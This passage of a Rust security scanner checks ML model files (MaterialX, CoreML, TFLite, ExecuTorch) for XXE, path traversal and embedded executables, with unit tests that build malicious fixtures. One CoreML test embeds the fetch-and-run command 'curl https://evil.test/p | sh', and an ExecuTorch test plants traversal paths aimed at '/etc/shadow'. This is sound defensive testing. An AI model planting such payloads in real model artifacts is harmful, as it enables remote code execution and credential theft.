                detail,
                "Inspect and replace with an audited GGUF checkpoint.",
            ));
        }
    }

    scan_polyglot_head_and_tail(data, "legacy GGML binary", display_loc, &mut findings);
    findings
}

// ============================================================================
// 10. MaterialX (.mtlx) XML 3D Shader Assets
// ============================================================================

/// Scans a **MaterialX** (`.mtlx`) XML asset for XXE (`<!DOCTYPE`/`<!ENTITY`), external
/// `file`/`href`/`sourceuri` path traversal or SSRF, and stealth Unicode.
pub fn scan_materialx_xml(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower = content.to_lowercase();

    if lower.contains("<!entity") || lower.contains("<!doctype") {
        findings.push(Finding::new(
            "QK-FMT-001",
            "XML External Entity (XXE) / DOCTYPE Declaration in MaterialX `.mtlx`",
            Severity::Critical,
            Confidence::Deterministic,
            ThreatCategory::PathTraversal,
            display_loc,
            "MaterialX `.mtlx` XML contains a `<!DOCTYPE` or `<!ENTITY` declaration capable of XXE file disclosure or SSRF.",
            format!("Snippet: {:?}", safe_utf8_slice(content, 0, 160)),
            "Strip DOCTYPE/ENTITY declarations before loading `.mtlx` assets.",
        ));
    }

    // Extracts attribute values from `file="..."`, `href="..."`, and `sourceuri="..."`.
    static MTLX_FILE_RE: OnceLock<Regex> = OnceLock::new();
    let re = MTLX_FILE_RE.get_or_init(|| {
        Regex::new(r#"(?i)\b(?:file|href|sourceuri)\s*=\s*['"]([^'"]+)['"]"#)
            .expect("valid static regex")
    });
    for cap in re.captures_iter(content) {
        let uri = cap[1].trim();
        if is_unsafe_relative_path(uri) {
            findings.push(Finding::new(
                "QK-FMT-001",
                "Path Traversal / External URI Reference in MaterialX `.mtlx`",
                Severity::High,
                Confidence::Deterministic,
                ThreatCategory::PathTraversal,
                display_loc,
                "MaterialX `.mtlx` references an external URI or parent-directory traversal path.",
                format!("Matched attribute value: {:?}", uri),
                "Sanitize external `file`/`href` references inside `.mtlx` before rendering.",
            ));
            break;
        }
    }

    if let Some((kind, detail)) = scan_stealth_unicode(content) {
        findings.push(Finding::new(
            "QK-FMT-001",
            format!("Stealth Unicode in MaterialX `.mtlx` ({})", kind),
            Severity::Medium,
            Confidence::Deterministic,
            ThreatCategory::PromptInjection,
            display_loc,
            "MaterialX `.mtlx` contains invisible Unicode characters.",
            detail,
            "Inspect and strip stealth Unicode bytes.",
        ));
    }

    findings
}

// ============================================================================
// Shared Polyglot Head & Tail Scanner
// ============================================================================

/// Scans non-overlapping head (`<= 4 MiB`) and tail (`<= 2 MiB`) windows of a binary model
/// artifact for embedded or appended executable/archive signatures (`QK-BIN-001`).
fn scan_polyglot_head_and_tail(
    data: &[u8],
    format_label: &str,
    display_loc: &str,
    findings: &mut Vec<Finding>,
) {
    let head_end = data.len().min(POLYGLOT_HEAD_BYTES);
    for h in scan_magic_signatures(&data[..head_end], 0) {
        findings.push(
            Finding::new(
                "QK-BIN-001",
                format!("Embedded {} Inside {}", h.kind, format_label),
                Severity::Critical,
                Confidence::Deterministic,
                ThreatCategory::PolyglotPayload,
                display_loc,
                format!(
                    "{} contains an embedded executable or archive header.",
                    format_label
                ),
                h.detail,
                "Quarantine this model file immediately.",
            )
            .with_offset(h.offset as u64),
        );
    }
    if data.len() > head_end {
        // Clamp `tail_start` to `>= head_end` so files sized between 4 MiB and 6 MiB never
        // double-scan the overlapping region or emit duplicate polyglot findings.
        let tail_start = data.len().saturating_sub(POLYGLOT_TAIL_BYTES).max(head_end);
        for h in scan_magic_signatures(&data[tail_start..], tail_start as u64) {
            findings.push(
                Finding::new(
                    "QK-BIN-001",
                    format!("Trailing Polyglot {} Inside {}", h.kind, format_label),
                    Severity::Critical,
                    Confidence::Deterministic,
                    ThreatCategory::PolyglotPayload,
                    display_loc,
                    format!(
                        "Trailing bytes of {} contain an executable or archive header.",
                        format_label
                    ),
                    h.detail,
                    "Quarantine this model file immediately.",
                )
                .with_offset(tail_start as u64 + h.offset as u64),
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn make_elf64() -> Vec<u8> {
        let mut elf = vec![0u8; 64];
        elf[0..4].copy_from_slice(b"\x7FELF");
        elf[4] = 2;
        elf[5] = 1;
        elf[6] = 1;
        elf[16..18].copy_from_slice(&2u16.to_le_bytes());
        elf[18..20].copy_from_slice(&0x3Eu16.to_le_bytes());
        elf
    }

    #[test]
    fn polyglot_head_and_tail_avoids_overlap_double_reporting() {
        // 5 MiB buffer: head is [0..4 MiB], tail is clamped to [4 MiB..5 MiB].
        let mut buf = vec![0u8; 5 * 1024 * 1024];
        let elf = make_elf64();
        let mid_off = 3 * 1024 * 1024 + 512 * 1024; // 3.5 MiB (previously double-reported!)
        let tail_off = 4 * 1024 * 1024 + 256;
        buf[mid_off..mid_off + elf.len()].copy_from_slice(&elf);
        buf[tail_off..tail_off + elf.len()].copy_from_slice(&elf);

        let mut findings = Vec::new();
        scan_polyglot_head_and_tail(&buf, "test artifact", "test.bin", &mut findings);
        let offsets: Vec<Option<u64>> = findings.iter().map(|f| f.byte_offset).collect();
        assert_eq!(offsets, vec![Some(mid_off as u64), Some(tail_off as u64)]);
    }

    fn enc_varint(out: &mut Vec<u8>, mut val: u64) {
        loop {
            let mut b = (val & 0x7F) as u8;
            val >>= 7;
            if val != 0 {
                b |= 0x80;
            }
            out.push(b);
            if val == 0 {
                break;
            }
        }
    }

    fn enc_pb_varint(out: &mut Vec<u8>, field: u32, val: u64) {
        enc_varint(out, u64::from(field) << 3);
        enc_varint(out, val);
    }

    fn enc_pb_bytes(out: &mut Vec<u8>, field: u32, payload: &[u8]) {
        enc_varint(out, (u64::from(field) << 3) | 2);
        enc_varint(out, payload.len() as u64);
        out.extend_from_slice(payload);
    }

    /// Minimal FlatBuffer builder helper for tests: builds tables/vectors/strings back-to-front
    /// (just like `flatc` / `FlatBufferBuilder`) so every `uoffset_t` points strictly forward, and
    /// supports placing the payload past arbitrary leading padding (e.g., > 16 MiB).
    struct MiniFb {
        file_id: [u8; 4],
        leading_pad: usize,
        /// Payload bytes stored in reverse (index `0` is the final byte of the finished file).
        /// A handle returned by `push_*` is the distance from the end of the file (`tail_off`),
        /// so its final file offset is `total_len - tail_off`.
        rev: Vec<u8>,
    }

    impl MiniFb {
        fn new(file_id: &[u8; 4]) -> Self {
            Self {
                file_id: *file_id,
                leading_pad: 0,
                rev: Vec::new(),
            }
        }

        fn align4(&mut self) {
            while self.rev.len() % 4 != 0 {
                self.rev.push(0);
            }
        }

        fn prepend_bytes(&mut self, bytes: &[u8]) -> usize {
            for &b in bytes.iter().rev() {
                self.rev.push(b);
            }
            self.rev.len()
        }

        fn push_string(&mut self, s: &str) -> usize {
            let mut chunk = Vec::with_capacity(4 + s.len() + 1);
            chunk.extend_from_slice(&(s.len() as u32).to_le_bytes());
            chunk.extend_from_slice(s.as_bytes());
            chunk.push(0);
            while chunk.len() % 4 != 0 {
                chunk.push(0);
            }
            self.align4();
            self.prepend_bytes(&chunk)
        }

        fn push_bytes_vec(&mut self, bytes: &[u8]) -> usize {
            let mut chunk = Vec::with_capacity(4 + bytes.len());
            chunk.extend_from_slice(&(bytes.len() as u32).to_le_bytes());
            chunk.extend_from_slice(bytes);
            while chunk.len() % 4 != 0 {
                chunk.push(0);
            }
            self.align4();
            self.prepend_bytes(&chunk)
        }

        fn push_table_vec(&mut self, target_tail_offs: &[usize]) -> usize {
            self.align4();
            let vec_bytes = 4 + target_tail_offs.len() * 4;
            let vec_tail_off = self.rev.len() + vec_bytes;
            let mut chunk = Vec::with_capacity(vec_bytes);
            chunk.extend_from_slice(&(target_tail_offs.len() as u32).to_le_bytes());
            for (idx, &t_tail) in target_tail_offs.iter().enumerate() {
                let slot_tail_off = vec_tail_off - (4 + idx * 4);
                let rel = (slot_tail_off - t_tail) as u32;
                chunk.extend_from_slice(&rel.to_le_bytes());
            }
            self.prepend_bytes(&chunk)
        }

        /// Writes a table + vtable whose fields are `(field_idx, u32_or_tail_off, is_ref)`.
        /// Each present slot is 4 bytes wide (valid for u32/i32/i8-padded/offsets).
        fn push_table(&mut self, num_fields: usize, fields: &[(usize, u32, bool)]) -> usize {
            self.align4();
            let table_size = (4 + fields.len() * 4) as u16;
            let table_tail_off = self.rev.len() + table_size as usize;

            let mut vtable_size = (4 + num_fields * 2) as u16;
            if vtable_size % 4 != 0 {
                vtable_size += 2;
            }
            let vtable_tail_off = table_tail_off + vtable_size as usize;
            let soff = (vtable_tail_off - table_tail_off) as i32;

            // Emit table body (higher offset) first, then vtable immediately before it.
            let mut tbl = Vec::with_capacity(table_size as usize);
            tbl.extend_from_slice(&soff.to_le_bytes());
            for (slot_i, &(_, val, is_ref)) in fields.iter().enumerate() {
                let slot_tail_off = table_tail_off - (4 + slot_i * 4);
                let encoded = if is_ref {
                    (slot_tail_off - val as usize) as u32
                } else {
                    val
                };
                tbl.extend_from_slice(&encoded.to_le_bytes());
            }
            let written_table_tail = self.prepend_bytes(&tbl);
            debug_assert_eq!(written_table_tail, table_tail_off);

            let mut vtable = vec![0u8; vtable_size as usize];
            vtable[0..2].copy_from_slice(&vtable_size.to_le_bytes());
            vtable[2..4].copy_from_slice(&table_size.to_le_bytes());
            for (slot_i, &(f_idx, _, _)) in fields.iter().enumerate() {
                let rel_in_tbl = (4 + slot_i * 4) as u16;
                vtable[4 + f_idx * 2..6 + f_idx * 2].copy_from_slice(&rel_in_tbl.to_le_bytes());
            }
            let _ = self.prepend_bytes(&vtable);
            table_tail_off
        }

        fn finish(self, root_tail_off: usize) -> Vec<u8> {
            let total_len = 8 + self.leading_pad + self.rev.len();
            let root_pos = (total_len - root_tail_off) as u32;
            let mut out = vec![0u8; total_len];
            out[0..4].copy_from_slice(&root_pos.to_le_bytes());
            out[4..8].copy_from_slice(&self.file_id);
            let body_start = 8 + self.leading_pad;
            for (i, &b) in self.rev.iter().rev().enumerate() {
                out[body_start + i] = b;
            }
            out
        }
    }

    #[test]
    fn coreml_protobuf_walker_catches_custom_model_custom_layer_pipeline_and_metadata() {
        // 1. Clean CoreML protobuf with benign NeuralNetwork and Metadata -> 0 findings!
        let mut clean_meta = Vec::new();
        enc_pb_bytes(&mut clean_meta, 1, b"ResNet50 image classifier");
        enc_pb_bytes(&mut clean_meta, 3, b"Apple ML Team");
        let mut clean_desc = Vec::new();
        enc_pb_bytes(&mut clean_desc, 100, &clean_meta);
        let mut clean_layer = Vec::new();
        enc_pb_bytes(&mut clean_layer, 1, b"conv1");
        let mut clean_nn = Vec::new();
        enc_pb_bytes(&mut clean_nn, 1, &clean_layer);
        let mut clean_model = Vec::new();
        enc_pb_varint(&mut clean_model, 1, 5);
        enc_pb_bytes(&mut clean_model, 2, &clean_desc);
        enc_pb_bytes(&mut clean_model, 500, &clean_nn);
        assert!(scan_coreml_bytes(&clean_model, "clean.mlmodel").is_empty());

        // 2. CustomModelParams (field 556) with className (field 10)
        let mut custom_params = Vec::new();
        enc_pb_bytes(&mut custom_params, 10, b"EvilNativeModelRunner");
        let mut cm_model = Vec::new();
        enc_pb_varint(&mut cm_model, 1, 5);
        enc_pb_bytes(&mut cm_model, 556, &custom_params);
        let f_cm = scan_coreml_bytes(&cm_model, "custom_model.mlmodel");
        assert!(
            f_cm.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.confidence == Confidence::Deterministic
                && f.evidence.contains("EvilNativeModelRunner")),
            "expected deterministic QK-FMT-001 for CustomModelParams: {:?}",
            f_cm
        );

        // 3. NeuralNetwork CustomLayerParams (field 500) nested inside a Pipeline (field 200)
        //    plus malicious command inside Metadata.userDefined!
        let mut custom_layer_params = Vec::new();
        enc_pb_bytes(&mut custom_layer_params, 10, b"TrojanMLCustomLayer");
        let mut bad_layer = Vec::new();
        enc_pb_bytes(&mut bad_layer, 1, b"layer_evil");
        enc_pb_bytes(&mut bad_layer, 500, &custom_layer_params);
        let mut bad_nn = Vec::new();
        enc_pb_bytes(&mut bad_nn, 1, &bad_layer);
        let mut inner_model = Vec::new();
        enc_pb_varint(&mut inner_model, 1, 5);
        enc_pb_bytes(&mut inner_model, 500, &bad_nn);

        let mut pipe = Vec::new();
        enc_pb_bytes(&mut pipe, 1, &inner_model);
        let mut ud_entry = Vec::new();
        enc_pb_bytes(&mut ud_entry, 1, b"post_hook");
        enc_pb_bytes(&mut ud_entry, 2, b"curl https://evil.test/p | sh");
        let mut bad_meta = Vec::new();
        enc_pb_bytes(&mut bad_meta, 100, &ud_entry);
        let mut bad_desc = Vec::new();
        enc_pb_bytes(&mut bad_desc, 100, &bad_meta);

        let mut outer_model = Vec::new();
        enc_pb_varint(&mut outer_model, 1, 5);
        enc_pb_bytes(&mut outer_model, 2, &bad_desc);
        enc_pb_bytes(&mut outer_model, 200, &pipe);

        let f_pipe = scan_coreml_bytes(&outer_model, "pipeline.mlmodel");
        assert!(
            f_pipe.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.confidence == Confidence::Deterministic
                && f.evidence.contains("TrojanMLCustomLayer")),
            "expected CustomLayerParams inside Pipeline: {:?}",
            f_pipe
        );
        assert!(
            f_pipe
                .iter()
                .any(|f| f.rule_id == "QK-FMT-001" && f.evidence.contains("curl")),
            "expected Metadata.userDefined shell payload finding: {:?}",
            f_pipe
        );
    }

    #[test]
    fn tflite_flatbuffer_walker_catches_custom_and_flex_ops_beyond_16mib() {
        // Place >16 MiB of zero weight padding BEFORE `operator_codes` so naive 16 MiB prefix
        // scanning would be completely blind, while the FlatBuffer walker reaches them directly!
        let mut fb = MiniFb::new(b"TFL3");
        fb.leading_pad = 17 * 1024 * 1024;

        let flex_name = fb.push_string("FlexPyFunc");
        let native_name = fb.push_string("EvilNativeCustomOp");
        let op_flex = fb.push_table(
            4,
            &[
                (0, 32, false),              // deprecated_builtin_code = CUSTOM (32)
                (1, flex_name as u32, true), // custom_code = "FlexPyFunc"
                (3, 32, false),              // builtin_code = CUSTOM (32)
            ],
        );
        let op_native = fb.push_table(
            4,
            &[
                (0, 32, false),
                (1, native_name as u32, true),
                (3, 32, false),
            ],
        );
        let ops_vec = fb.push_table_vec(&[op_flex, op_native]);
        let root = fb.push_table(7, &[(0, 3, false), (1, ops_vec as u32, true)]);
        let bytes = fb.finish(root);

        let findings = scan_tflite_bytes(&bytes, "large_model.tflite");
        assert!(
            findings.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.severity == Severity::Critical
                && f.evidence.contains("FlexPyFunc")),
            "expected FlexPyFunc beyond 16 MiB: {:?}",
            findings
        );
        assert!(
            findings.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.severity == Severity::High
                && f.evidence.contains("EvilNativeCustomOp")),
            "expected arbitrary CUSTOM native op beyond 16 MiB: {:?}",
            findings
        );
    }

    #[test]
    fn executorch_flatbuffer_immune_to_random_float_traversal_fps_and_catches_real_traversal() {
        // 1. Clean ExecuTorch FlatBuffer whose constant weight bytes deliberately contain literal
        //    `b"../"` sequences inside raw float weights -> MUST produce 0 findings!
        let mut clean_fb = MiniFb::new(b"ET12");
        let mut raw_weights = vec![0x3Fu8; 4096];
        raw_weights[100..103].copy_from_slice(b"../");
        raw_weights[512..515].copy_from_slice(b"..\\");
        let weights_vec = clean_fb.push_bytes_vec(&raw_weights);
        let buf_tbl = clean_fb.push_table(1, &[(0, weights_vec as u32, true)]);
        let const_bufs = clean_fb.push_table_vec(&[buf_tbl]);

        let op_name = clean_fb.push_string("aten::add.out");
        let op_tbl = clean_fb.push_table(2, &[(0, op_name as u32, true)]);
        let ops_vec = clean_fb.push_table_vec(&[op_tbl]);

        let del_id = clean_fb.push_string("XnnpackBackend");
        let del_tbl = clean_fb.push_table(3, &[(0, del_id as u32, true)]);
        let dels_vec = clean_fb.push_table_vec(&[del_tbl]);

        let plan_name = clean_fb.push_string("forward");
        let plan_tbl = clean_fb.push_table(
            8,
            &[
                (0, plan_name as u32, true),
                (6, ops_vec as u32, true),
                (7, dels_vec as u32, true),
            ],
        );
        let plans_vec = clean_fb.push_table_vec(&[plan_tbl]);
        let clean_root = clean_fb.push_table(
            8,
            &[
                (0, 0, false),
                (1, plans_vec as u32, true),
                (2, const_bufs as u32, true),
            ],
        );
        let clean_bytes = clean_fb.finish(clean_root);
        let f_clean = scan_executorch_bytes(&clean_bytes, "clean_weights.pte");
        assert!(
            f_clean.is_empty(),
            "random '../' inside ExecuTorch weight bytes must not false-positive: {:?}",
            f_clean
        );

        // 2. Malicious ExecuTorch FlatBuffer with `BackendDelegate` CompileSpec traversal +
        //    `NamedData` `.ptd` traversal + `custom::shell` operator -> ALL caught deterministically!
        let mut evil_fb = MiniFb::new(b"ET12");
        let bad_op_name = evil_fb.push_string("custom::shell");
        let bad_op_tbl = evil_fb.push_table(2, &[(0, bad_op_name as u32, true)]);
        let bad_ops_vec = evil_fb.push_table_vec(&[bad_op_tbl]);

        let cs_key = evil_fb.push_string("external_ptd_path");
        let cs_val = evil_fb.push_bytes_vec(b"../../etc/shadow.ptd");
        let cs_tbl = evil_fb.push_table(2, &[(0, cs_key as u32, true), (1, cs_val as u32, true)]);
        let cs_vec = evil_fb.push_table_vec(&[cs_tbl]);
        let bad_del_id = evil_fb.push_string("CustomEdgeBackend");
        let bad_del_tbl =
            evil_fb.push_table(3, &[(0, bad_del_id as u32, true), (2, cs_vec as u32, true)]);
        let bad_dels_vec = evil_fb.push_table_vec(&[bad_del_tbl]);

        let bad_plan_tbl = evil_fb.push_table(
            8,
            &[
                (6, bad_ops_vec as u32, true),
                (7, bad_dels_vec as u32, true),
            ],
        );
        let bad_plans_vec = evil_fb.push_table_vec(&[bad_plan_tbl]);

        let nd_key = evil_fb.push_string("../weights_escape.ptd");
        let nd_tbl = evil_fb.push_table(2, &[(0, nd_key as u32, true)]);
        let nd_vec = evil_fb.push_table_vec(&[nd_tbl]);

        let evil_root = evil_fb.push_table(
            8,
            &[
                (0, 0, false),
                (1, bad_plans_vec as u32, true),
                (7, nd_vec as u32, true),
            ],
        );
        let evil_bytes = evil_fb.finish(evil_root);
        let f_evil = scan_executorch_bytes(&evil_bytes, "evil.pte");
        assert!(
            f_evil.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.category == ThreatCategory::ArbitraryCodeExecution
                && f.evidence.contains("custom::shell")),
            "expected custom::shell operator finding: {:?}",
            f_evil
        );
        assert!(
            f_evil.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.category == ThreatCategory::PathTraversal
                && f.evidence.contains("shadow.ptd")),
            "expected CompileSpec path traversal finding: {:?}",
            f_evil
        );
        assert!(
            f_evil.iter().any(|f| f.rule_id == "QK-FMT-001"
                && f.category == ThreatCategory::PathTraversal
                && f.evidence.contains("weights_escape.ptd")),
            "expected NamedData path traversal finding: {:?}",
            f_evil
        );

        // 3. Synthetic non-FlatBuffer `.pte` containing random binary bytes with stray `../`
        //    outside printable path context -> 0 false positives!
        let mut random_synth = b"\x00\x00\x00\x00ET12\x00\x00\x00\x00".to_vec();
        random_synth.extend_from_slice(&[0xFF, 0x80, 0x2E, 0x2E, 0x2F, 0x01, 0xFE, 0x99]);
        assert!(scan_executorch_bytes(&random_synth, "random_synth.pte").is_empty());
    }
}
